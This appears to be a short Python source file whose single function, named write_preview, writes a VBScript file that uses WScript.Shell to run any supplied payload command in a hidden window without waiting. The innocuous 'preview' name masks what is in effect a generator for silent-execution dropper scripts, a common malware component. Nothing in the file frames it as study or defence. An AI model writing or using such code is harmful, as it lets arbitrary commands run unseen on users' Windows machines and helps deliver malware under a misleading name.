from pathlib import Path
def write_preview(path, payload):
    template = 'CreateObject("WScript.Shell").Run "{payload}", 0, False'
    Path(path).write_text(template.format(payload=payload))
